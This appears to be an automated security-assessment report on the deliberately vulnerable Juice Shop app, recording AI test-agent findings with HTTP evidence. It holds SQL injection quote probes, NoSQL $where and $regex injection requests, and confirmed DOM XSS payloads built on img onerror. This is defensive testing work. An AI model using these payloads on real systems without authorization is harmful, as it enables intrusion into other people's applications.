[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 8** (balanced '"') · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
engine error: no
```

```http
POST /rest/user/login HTTP/1.1
content-type: application/json

{"password":"[credential withheld]","email":"⟦nonexistent_vrf03789013@example.com\⟧"⟦\⟧""}

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Invalid email or password.
```

**Control · step 10** (balanced '`') · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
engine error: no
```

```http
POST /rest/user/login HTTP/1.1
content-type: application/json

{"password":"[credential withheld]","email":"⟦nonexistent_vrf03789013@example.com``⟧"}

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Invalid email or password.
```

**Control · step 14** (balanced '"') · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
engine error: no
```

```http
POST /rest/user/login HTTP/1.1
content-type: application/json

{"password":"[credential withheld]","email":"⟦nonexistent_vrf03789013@example.com\⟧"⟦\⟧""}

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Invalid email or password.
```

**Control · step 16** (balanced '`') · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
engine error: no
```

```http
POST /rest/user/login HTTP/1.1
content-type: application/json

{"password":"[credential withheld]","email":"⟦nonexistent_vrf03789013@example.com``⟧"}

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Invalid email or password.
```

**Attack · step 9** (syntax break '`') · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
engine error: no
```

```http
POST /rest/user/login HTTP/1.1
content-type: application/json

{"password":"[credential withheld]","email":"⟦nonexistent_vrf03789013@example.com`⟧"}

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Invalid email or password.
```

**Attack · step 13** (syntax break '"') · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
engine error: no
```

```http
POST /rest/user/login HTTP/1.1
content-type: application/json

{"password":"[credential withheld]","email":"⟦nonexistent_vrf03789013@example.com\⟧"⟦"}⟧

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Invalid email or password.
```

**Attack · step 15** (syntax break '`') · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
engine error: no
```

```http
POST /rest/user/login HTTP/1.1
content-type: application/json

{"password":"[credential withheld]","email":"⟦nonexistent_vrf03789013@example.com`⟧"}

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Invalid email or password.
```

Cross-run key `routes/login.ts|CWE-89` · files: `evidence/T-013-7c48fd266c1f723e-exchanges.json`, `evidence/T-013-7c48fd266c1f723e-poc.har`, `evidence/T-013-7c48fd266c1f723e-sql-injection-in-login-query-http-1.png`, `evidence/T-013-7c48fd266c1f723e-sql-injection-in-login-query-http-2.png` · [test details](#details-t-013)

#### ▫ T-013 · SQL injection in login query — routes/login.ts:34 · variant variant-002

| Result | Severity | Weakness | In the assessment report |
| --- | --- | --- | --- |
| ▫ **Not tested** | 🔴 Critical, unchanged | CWE-89 · injection | [F-013](../../../../../../results/juice-shop/appsec-assessment-juice-shop-standard.html#t-013) |

**Why not confirmed:** Not tested: the finding was already confirmed through variant-001.

Cross-run key `routes/login.ts|CWE-89`

### NoSQL injection

<a id="t-031"></a>
#### 🟨 T-031 · NoSQL $where injection in product reviews — routes/showProductReviews.ts:36

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟠 High, unchanged | CWE-943 · injection | needs-attention | 2026-12-06 16:01 UTC | [F-031](../../../../../../results/juice-shop/appsec-assessment-juice-shop-standard.html#t-031) |

**Why not confirmed:** No proof: the test ran, but the true predicates produced an empty observation; choose a signal present when the condition holds.

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 2 | `GET /rest/products/1/reviews` | anonymous | 200, 395 bytes |
| **5** | `GET /rest/products/1/reviews` | anonymous | 200, 395 bytes |
| **6** | `GET /rest/products/1%20%26%26%20%28629756%3D%3D%3D629756%29/reviews` | anonymous | 200, 30 bytes |
| **7** | `GET /rest/products/1%20%26%26%20%28629756%3D%3D%3D634150%29/reviews` | anonymous | 200, 30 bytes |
| **8** | `GET /rest/products/1%20%26%26%20%28634150%21%3D%3D629756%29/reviews` | anonymous | 200, 30 bytes |
| **9** | `GET /rest/products/1%20%26%26%20%28634150%21%3D%3D634150%29/reviews` | anonymous | 200, 30 bytes |
| **10** | `GET /rest/products/1/reviews` | anonymous | 200, 395 bytes |
| **11** | `GET /rest/products/1%20%26%26%20%28629756%3D%3D%3D629756%29/reviews` | anonymous | 200, 30 bytes |
| **12** | `GET /rest/products/1%20%26%26%20%28629756%3D%3D%3D634150%29/reviews` | anonymous | 200, 30 bytes |
| **13** | `GET /rest/products/1%20%26%26%20%28634150%21%3D%3D629756%29/reviews` | anonymous | 200, 30 bytes |
| **14** | `GET /rest/products/1%20%26%26%20%28634150%21%3D%3D634150%29/reviews` | anonymous | 200, 30 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-031-cd7f81f9d819b038-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 5, which is not an exact quote from its recorded answer; mark 1, which is not in the answer shown of step 5. After them follow, as the Verifier shows them, the steps the verdict also rests on that the test agent left out: 10, 11, 12, 13, 14.

```text
Test agent's account: Attempted to prove $where JS predicate injection via the product id path parameter by sending repeated true/false boolean JS predicate pairs. All controls (true and false alike) returned an identical empty result set, differing from the baseline's nonempty result, so no behavioral split confirming predicate evaluation was observed; this is consistent with the id being cast via Number() (non-chall…
```

**Normal request · step 5** · `GET /rest/products/1/reviews` as anonymous → 200, 395 bytes

```text
Test agent: Baseline request with numeric id=1 returns 2 reviews
```

```http
GET /rest/products/1/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8
```

**Attack · step 6** · `GET /rest/products/1%20%26%26%20%28629756%3D%3D%3D629756%29/reviews` as anonymous → 200, 30 bytes

```text
Test agent: True predicate control (1 && true) returns empty result instead of baseline reviews
⟦"data":[]⟧: True predicate control collapses to empty, same as false control
```

```http
GET /rest/products/1 && (629756===629756)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success",⟦"data":[]⟧}
```

**Control · step 7** · `GET /rest/products/1%20%26%26%20%28629756%3D%3D%3D634150%29/reviews` as anonymous → 200, 30 bytes

```text
Test agent: False predicate control returns the same empty result as the true control
```

```http
GET /rest/products/1 && (629756===634150)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Attack · step 8** · `GET /rest/products/1%20%26%26%20%28634150%21%3D%3D629756%29/reviews` as anonymous → 200, 30 bytes

```text
Test agent: Second true predicate pair, repeated
```

```http
GET /rest/products/1 && (634150!==629756)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Control · step 9** · `GET /rest/products/1%20%26%26%20%28634150%21%3D%3D634150%29/reviews` as anonymous → 200, 30 bytes

```text
Test agent: Second false predicate pair, repeated
```

```http
GET /rest/products/1 && (634150!==634150)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Normal request · step 10** (baseline input) · `GET /rest/products/1/reviews` as anonymous → 200, 395 bytes

```http
GET /rest/products/1/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"4tALjfwuYYvnb9yjG","liked":true},{"message":"Great! We'll have an apple party. Everyone brings an apple and - STUFFS IT DOWN EACH OTHER'S THROAT!","author":"basil@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"R49NunjCBw4xGgu5C","liked":true}]}
```

**Attack · step 11** (true condition) · `GET /rest/products/1%20%26%26%20%28629756%3D%3D%3D629756%29/reviews` as anonymous → 200, 30 bytes

```text
Compared with the false condition in step 12: same status 200, the same /data (0 entries).
```

```http
GET /rest/products/1%20%26%26%20%28629756%3D%3D%3D629756%29/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Attack · step 12** (false condition) · `GET /rest/products/1%20%26%26%20%28629756%3D%3D%3D634150%29/reviews` as anonymous → 200, 30 bytes

```text
Compared with the normal request in step 5: same status 200; /data has 2 entries there and 0 entries here.
```

```http
GET /rest/products/1%20%26%26%20%28629756%3D%3D%3D634150%29/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Attack · step 13** (true condition, second form) · `GET /rest/products/1%20%26%26%20%28634150%21%3D%3D629756%29/reviews` as anonymous → 200, 30 bytes

```text
Compared with the false condition, second form in step 14: same status 200, the same /data (0 entries).
```

```http
GET /rest/products/1%20%26%26%20%28634150%21%3D%3D629756%29/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Attack · step 14** (false condition, second form) · `GET /rest/products/1%20%26%26%20%28634150%21%3D%3D634150%29/reviews` as anonymous → 200, 30 bytes

```text
Compared with the normal request in step 5: same status 200; /data has 2 entries there and 0 entries here.
```

```http
GET /rest/products/1%20%26%26%20%28634150%21%3D%3D634150%29/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

Cross-run key `routes/showproductreviews.ts|CWE-943` · files: `evidence/T-031-cd7f81f9d819b038-poc.har`, `evidence/T-031-cd7f81f9d819b038-nosql-where-injection-in-product-reviews-http-1.png`, `evidence/T-031-cd7f81f9d819b038-nosql-where-injection-in-product-reviews-http-2.png` · [test details](#details-t-031)

<a id="t-032"></a>
#### 🟨 T-032 · NoSQL $where injection in order tracking — routes/trackOrder.ts:18

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟠 High, unchanged | CWE-943 · injection | needs-attention | 2026-12-06 16:03 UTC | [F-032](../../../../../../results/juice-shop/appsec-assessment-juice-shop-standard.html#t-032) |

**Why not confirmed:** Agent's assessment: Source confirms id is spliced into a $where JS predicate without sanitization when the challenge flag is off (step 1), and route mapping is confirmed (step 5).

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **7** | `GET /rest/track-order/vrf528412ff-test%27` | anonymous | 200, 60 bytes |
| 8 | `GET /rest/order-history` | account-1 | 200, 30 bytes |
| **10** | `GET /rest/order-history` | admin-1 | 200, 594 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-032-6320ba72422a885d-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Step 7** · `GET /rest/track-order/vrf528412ff-test%27` as anonymous → 200, 60 bytes

```http
GET /rest/track-order/vrf528412ff-test%27 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"vrf528412ff-test"}]}
```

**Step 10** · `GET /rest/order-history` as admin-1 → 200, 594 bytes

```http
GET /rest/order-history HTTP/1.1
authorization: [identity admin-1]

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"5267-8c9094755e9541d1","email":"*dm*n@j**c*-sh.*p","totalPrice":8.96,"bonus":0,"products":[{"quantity":3,"name":"Apple Juice (1000ml)","price":1.99,"total":5.97,"bonus":0},{"quantity":1,"name":"Orange Juice (1000ml)","price":2.99,"total":2.99,"bonus":0}],"eta":"5","delivered":false,"_id":"nLyEeDsMWKnXaJvth"},{"orderId":"5267-25611c76f4017def","email":"*dm*n@j**c*-sh.*p","totalPrice":26.97,"bonus":3,"products":[{"quantity":3,"name":"Eggfruit Juice (500ml)","price":8.99,"total":26.97,"bonus":3}],"eta":"0","delivered":true,"_id":"cDvoQfLXtQeitigwp"}]}
```

Cross-run key `routes/trackorder.ts|CWE-943` · files: `evidence/T-032-6320ba72422a885d-poc.har`, `evidence/T-032-6320ba72422a885d-nosql-where-injection-in-order-tracking-http-1.png` · [test details](#details-t-032)

<a id="t-091"></a>
#### 🟨 T-091 · NoSQL operator injection in review like — routes/likeProductReviews.ts:35

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟡 Medium, unchanged | CWE-943 · injection | clear | 2026-12-06 16:07 UTC | [F-091](../../../../../../results/juice-shop/appsec-assessment-juice-shop-standard.html#t-091) |

**Why not confirmed:** No proof: the test ran, but the controls stopped at step 15, where control 'baseline #1' got no answer.

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 4 | `GET /rest/products/1/reviews` | account-1 | 200, 369 bytes |
| **7** | `POST /rest/products/reviews` | account-1 | 400, 24 bytes |
| **8** | `POST /rest/products/reviews` | account-1 | 404, 21 bytes |
| **9** | `POST /rest/products/reviews` | account-1 | 400, 24 bytes |
| **10** | `POST /rest/products/reviews` | account-1 | 404, 21 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-091-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Step 7** · `POST /rest/products/reviews` as account-1 → 400, 24 bytes

```text
engine error: no
```

```http
POST /rest/products/reviews HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"id":{"$regex":"⟦(vrfbe462ec1843ed2f6⟧"}}

HTTP/1.1 400 Bad Request
content-type: application/json; charset=utf-8

{"error":"Wrong Params"}
```

**Step 8** · `POST /rest/products/reviews` as account-1 → 404, 21 bytes

```text
engine error: no
```

```http
POST /rest/products/reviews HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"id":{"$regex":"⟦vrfbe462ec1843ed2f6⟧"}}

HTTP/1.1 404 Not Found
content-type: application/json; charset=utf-8

{"error":"Not found"}
```

**Step 9** · `POST /rest/products/reviews` as account-1 → 400, 24 bytes

```text
engine error: no
```

```http
POST /rest/products/reviews HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"id":{"$regex":"⟦(vrfbe462ec1843ed2f6⟧"}}

HTTP/1.1 400 Bad Request
content-type: application/json; charset=utf-8

{"error":"Wrong Params"}
```

**Step 10** · `POST /rest/products/reviews` as account-1 → 404, 21 bytes

```text
engine error: no
```

```http
POST /rest/products/reviews HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"id":{"$regex":"⟦vrfbe462ec1843ed2f6⟧"}}

HTTP/1.1 404 Not Found
content-type: application/json; charset=utf-8

{"error":"Not found"}
```

Cross-run key `routes/likeproductreviews.ts|CWE-943` · files: `evidence/T-091-poc.har`, `evidence/T-091-nosql-operator-injection-in-review-like-http-1.png` · [test details](#details-t-091)

### Cross-Site Scripting (XSS)

<a id="t-038"></a>
#### 🟥 T-038 · DOM XSS — search-result.component.html:11

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, high confidence | 🟠 High, unchanged | CWE-79 · XSS | not-reviewed | 2026-12-06 16:08 UTC | [F-038](../../../../../../results/juice-shop/appsec-assessment-juice-shop-standard.html#t-038) |

**What the test showed:** Cross-site scripting, because a script sent in the request ran in the browser.

- ✓ **Why this proves it:** The browser showed a dialog with the Verifier's random marker. Only a script that ran can produce it; a payload that is merely reflected in the answer does not count.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **1** | `browser GET /#/search?q=<img src=x onerror="alert('vrf2a5c6c65'.concat('dce785e3'))">` | anonymous | 200, 9984 bytes, marker executed, 42 requests |

##### Exploit in the application

![Application screenshot evidence/T-038-1c48c1664c7cef78-dom-xss.png](evidence/T-038-1c48c1664c7cef78-dom-xss.png)

```text
Application browser capture; highlights and captions added by the Verifier. Illustrates recorded step 1. View as anonymous. Dialog drawn from the recorded execution event.
```

```text
Test agent's explanation: Screenshot shows the search page after the injected onerror payload fired an alert dialog with the marker value.
```


##### Evidence images

![Evidence image evidence/T-038-1c48c1664c7cef78-dom-xss-http-2.png](evidence/T-038-1c48c1664c7cef78-dom-xss-http-2.png)

![Evidence image evidence/T-038-1c48c1664c7cef78-dom-xss-explanation-1.png](evidence/T-038-1c48c1664c7cef78-dom-xss-explanation-1.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-038-1c48c1664c7cef78-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record.

```text
Test agent's account: The attacker supplies a link whose fragment carries an img onerror payload in q; the browser loaded the app and the payload ran as script. The recorded HTTP answer shows only the app shell.
```

**Attack · step 1** · `GET /#/search?q=<img src=x onerror="alert('vrf2a5c6c65'.concat('dce785e3'))">` as anonymous → 200, 9984 bytes, marker executed, 42 requests

```text
Test agent: Anonymous browser opens search route with payload in fragment; app shell loads
Verifier's observation: marker executed
⟦HTTP/1.1 200 OK⟧: App shell loaded; payload then handled in the browser
```

```http
GET / HTTP/1.1

⟦HTTP/1.1 200 OK⟧
content-type: text/html; charset=UTF-8

⟦HTTP/1.1 200 OK⟧
```

Cross-run key `frontend/src/app/search-result/search-result.component.html|CWE-79` · files: `evidence/T-038-1c48c1664c7cef78-dom-xss.json`, `evidence/T-038-1c48c1664c7cef78-dom-xss.png`, `evidence/T-038-1c48c1664c7cef78-poc.har`, `evidence/T-038-1c48c1664c7cef78-dom-xss-http-2.png`, `evidence/T-038-1c48c1664c7cef78-dom-xss-explanation-1.png` · [test details](#details-t-038)

<a id="t-040"></a>
#### 🟥 T-040 · Search query parameter rendered as trusted HTML — search-result.component.ts:146

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, high confidence | 🟠 High, unchanged | CWE-79 · XSS | not-reviewed | 2026-12-06 16:09 UTC | [F-040](../../../../../../results/juice-shop/appsec-assessment-juice-shop-standard.html#t-040) |

**What the test showed:** Cross-site scripting, because a script sent in the request ran in the browser.

- ✓ **Why this proves it:** The browser showed a dialog with the Verifier's random marker. Only a script that ran can produce it; a payload that is merely reflected in the answer does not count.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **1** | `browser GET /#/search?q=%3Cimg%20src%3Dx%20onerror%3D%22alert(%27vrf007e8ddc%27.concat(%2…` | anonymous | 200, 9984 bytes, marker executed, 42 requests |

##### Exploit in the application

![Application screenshot evidence/T-040-bc1c1d1380921e85-search-query-parameter-rendered-as-trusted-html.png](evidence/T-040-bc1c1d1380921e85-search-query-parameter-rendered-as-trusted-html.png)

```text
Application browser capture; highlights and captions added by the Verifier. Illustrates recorded step 1. View as anonymous. Dialog drawn from the recorded execution event.
```

```text
Test agent's explanation: Screenshot shows the search page after navigation, with the injected img tag triggering a JavaScript alert dialog containing the proof marker.
```


##### Evidence images

![Evidence image evidence/T-040-bc1c1d1380921e85-search-query-parameter-rendered-as-trusted-html-http-1.png](evidence/T-040-bc1c1d1380921e85-search-query-parameter-rendered-as-trusted-html-http-1.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-040-bc1c1d1380921e85-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 1, which is not an exact quote from its recorded answer.

```text
Test agent's account: An attacker-crafted link with an HTML payload in the q parameter causes the search page to render it via innerHTML, executing injected JavaScript (alert with the finding marker) in the victim's browser session.
```

**Attack · step 1** · `GET /#/search?q=%3Cimg%20src%3Dx%20onerror%3D%22alert(%27vrf007e8ddc%27.concat(%27cd40457…` as anonymous → 200, 9984 bytes, marker executed, 42 requests

```text
Test agent: Navigated to the search page with an HTML payload in the q parameter; the payload executed as script in the page.
Verifier's observation: marker executed
```

```http
GET / HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=UTF-8
```

Cross-run key `frontend/src/app/search-result/search-result.component.ts|CWE-79` · files: `evidence/T-040-bc1c1d1380921e85-search-query-parameter-rendered-as-trusted-html.json`, `evidence/T-040-bc1c1d1380921e85-search-query-parameter-rendered-as-trusted-html.png`, `evidence/T-040-bc1c1d1380921e85-poc.har`, `evidence/T-040-bc1c1d1380921e85-search-query-parameter-rendered-as-trusted-html-http-1.png` · [test details](#details-t-040)

<a id="t-035"></a>
#### 🟨 T-035 · Stored DOM XSS — about.component.ts:120

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟠 High, unchanged | CWE-79 · XSS | clear | 2026-12-06 16:11 UTC | [F-035](../../../../../../results/juice-shop/appsec-assessment-juice-shop-standard.html#t-035) |

**Why not confirmed:** Agent's assessment: The source confirms the sink: about.component.ts:120 concatenates feedback comment into HTML and calls bypassSecurityTrustHtml before binding via [innerHTML], consistent with a stored DOM XSS if a feedback containing a script payload is ac….

- **Deviation:** Could not complete the write step (POST feedback) because the tool controller repeatedly refused the only literal, source-evidenced feedback-submission routes as not matching the finding's declared routes, despite them being directly read from server.ts and feedback.service.ts in this session.

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 6 | `GET /rest/captcha` | anonymous | 200, 47 bytes |

Cross-run key `frontend/src/app/about/about.component.ts|CWE-79` · files: `evidence/T-035-poc.har`, `evidence/T-035-stored-dom-xss-http-1.png` · [test details](#details-t-035)

<a id="t-036"></a>
#### 🟨 T-036 · Stored XSS — administration.component.ts:92

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟠 High, unchanged | CWE-79 · XSS | needs-attention | 2026-12-06 16:14 UTC | [F-036](../../../../../../results/juice-shop/appsec-assessment-juice-shop-standard.html#t-036) |

**Why not confirmed:** Agent's assessment: Source review confirms feedback.comment passes through a sanitizer whose active branch depends on challenge-flag state (security.sanitizeHtml vs security.sanitizeSecure in models/feedback.ts), and the admin UI binds comment/email via inner….

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 7 | `GET /rest/captcha` | anonymous | 200, 49 bytes |

Cross-run key `frontend/src/app/administration/administration.component.ts|CWE-79` · files: `evidence/T-036-poc.har`, `evidence/T-036-stored-xss-http-1.png` · [test details](#details-t-036)

<a id="t-037"></a>
#### 🟨 T-037 · DOM XSS — data-export.component.ts:72

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟠 High, unchanged | CWE-79 · XSS | needs-attention | 2026-12-06 16:16 UTC | [F-037](../../../../../../results/juice-shop/appsec-assessment-juice-shop-standard.html#t-037) |

**Why not confirmed:** Agent's assessment: The finding concerns document.write of userData (username/email/memories/orders/reviews) returned by POST /rest/user/data-export.

- **Deviation:** Could not identify an evidenced route to stored-inject the marker into a userData field before budget exhausted; no write or browser_check was performed, so neither confirmation nor a reproducible negative result could be established.

Cross-run key `frontend/src/app/data-export/data-export.component.ts|CWE-79` · [test details](#details-t-037)

<a id="t-039"></a>
#### 🟨 T-039 · Product descriptions rendered as trusted HTML — search-result.component.ts:113

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟠 High, unchanged | CWE-79 · XSS | clear | 2026-12-06 16:17 UTC | [F-039](../../../../../../results/juice-shop/appsec-assessment-juice-shop-standard.html#t-039) |

**Why not confirmed:** Agent's assessment: The finding states the write path and server-side sanitization for product descriptions were not shown.

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 6 | `GET /rest/products/search?q=` | anonymous | 200, 26963 bytes |

Cross-run key `frontend/src/app/search-result/search-result.component.ts|CWE-79` · files: `evidence/T-039-poc.har`, `evidence/T-039-product-descriptions-rendered-as-trusted-html-http-1.png` · [test details](#details-t-039)

<a id="t-093"></a>
#### 🟨 T-093 · DOM XSS — last-login-ip.component.ts:40

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟡 Medium, unchanged | CWE-79 · XSS | clear | 2026-12-06 16:20 UTC | [F-093](../../../../../../results/juice-shop/appsec-assessment-juice-shop-standard.html#t-093) |

**Why not confirmed:** Agent's assessment: The sink at last-login-ip.component.ts:40 uses bypassSecurityTrustHtml on payload.data.lastLoginIp from the decoded JWT, which would execute injected HTML/script if the stored value contains markup.

Cross-run key `frontend/src/app/last-login-ip/last-login-ip.component.ts|CWE-79` · [test details](#details-t-093)

<a id="t-094"></a>
#### 🟨 T-094 · Tracked order ID rendered as trusted HTML — track-result.component.ts:49

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟡 Medium, unchanged | CWE-79 · XSS | needs-attention | 2026-12-06 16:20 UTC | [F-094](../../../../../../results/juice-shop/appsec-assessment-juice-shop-standard.html#t-094) |

**Why not confirmed:** Model refused to answer: Claude CLI call failed: model_refused (cyber, exit 1). Another model (--model) or a new run may get further.

Cross-run key `frontend/src/app/track-result/track-result.component.ts|CWE-79` · [test details](#details-t-094)

<a id="t-095"></a>
#### 🟨 T-095 · Product description stored without sanitization — models/product.ts:54

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟡 Medium, unchanged | CWE-79 · XSS | clear | 2026-12-06 16:22 UTC | [F-095](../../../../../../results/juice-shop/appsec-assessment-juice-shop-standard.html#t-095) |

**Why not confirmed:** Agent's assessment: The finding concerns models/product.ts:54 where the description setter skips sanitization when restfulXssChallenge is enabled.

- **Deviation:** Could not execute the write step required to store the XSS payload because the controller refused the POST /api/Products request as not matching an evidenced/declared route for this finding, despite server.ts source confirming the route exists. This blocked the full proof chain (store -&gt; render -&gt; execute).

Cross-run key `models/product.ts|CWE-79` · [test details](#details-t-095)

<a id="t-096"></a>
#### 🟨 T-096 · User email and username setters skip sanitization — models/user.ts:60

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided** | 🟡 Medium, unchanged | CWE-79 · XSS | not-reviewed | 2026-12-06 16:23 UTC | [F-096](../../../../../../results/juice-shop/appsec-assessment-juice-shop-standard.html#t-096) |

**Why not confirmed:** Limit reached: the run's time limit; raise it with --max-duration.

Cross-run key `models/user.ts|CWE-79` · [test details](#details-t-096)

## Appendix: test details

The test agent's plan and own words and the evidence review, per finding. They are not proof: a verdict rests only on the steps the Verifier checked.

<a id="details-t-008"></a>
<details>
<summary>T-008: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 5
  path: /rest/products/search
  hypothesis: q is concatenated unsanitized into a single-quoted SQL LIKE string in routes/search.ts:23, so a quote-closing
    predicate changes which products are returned.
```

**Test agent's explanation** (not proof)

```text
The control-character probe showed a stable, reproducible asymmetry on the q parameter at /rest/products/search: a single unbalanced quote (apple') consistently caused a backend SQL engine error (status 500, engine_error true) across two repetitions, while the balanced counterpart (apple'') and the double-quote and backtick breaks/balances all returned normal 200 responses. This matches the hypothesis that q is concatenated unsanitized into a single-quoted SQL LIKE string in routes/search.ts:23, confirming unsanitized string interpolation leading to SQL injection. The double-quote and backtick probes behaving identically (no error) further isolates the single-quote as the SQL string delimiter in use, consistent with the source snippet read at step 1.
```

**Other observations** (not verified)

```text
Source at routes/search.ts:23 confirms raw string interpolation of req.query.q into a SQL LIKE clause without parameter binding, matching the observed error/no-error split.
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

#### Evidence review

Needs-attention after 2 of 2 correction rounds and 3 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-008-ee642c554ebaae1c-sql-injection-in-product-search-query-http-2.png`, `evidence/T-008-ee642c554ebaae1c-sql-injection-in-product-search-query-http-3.png`.

```text
Two correction rounds reached; unresolved issues remain.

Open issues:
- The panel's summary cites routes/search.ts:23 as the concatenation claim, but no source excerpt or step-1 evidence is shown.
```

</details>

<a id="details-t-013"></a>
<details>
<summary>T-013 · variant variant-001: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 4
  path: /rest/user/login
  hypothesis: req.body.email is concatenated into raw SQL; a quote closing the literal plus comment alters WHERE
    clause, bypassing password check.
```

**Test agent's explanation** (not proof)

```text
The error_probe control-character probe demonstrated that an unbalanced single quote in the email field consistently causes a backend SQL engine error (500, engine_error=true), while the balanced counterpart with two quotes does not (401, engine_error=false). This was reproduced twice. This confirms req.body.email is concatenated unescaped into the raw SQL string at routes/login.ts:34, as the quote breaks query syntax causing a database error, and the balanced form restores valid syntax, proving the injection point exists exactly where the source shows string interpolation without parameterization.
```

**Other observations** (not verified)

```text
Double-quote and backtick characters did not break the query, consistent with a single-quoted string literal context in the SQL.
The 500/engine_error response for the unbalanced single quote and 401/no-error for the balanced quote form two stable, repeatable classes across two trials each.
```

#### Technical QA

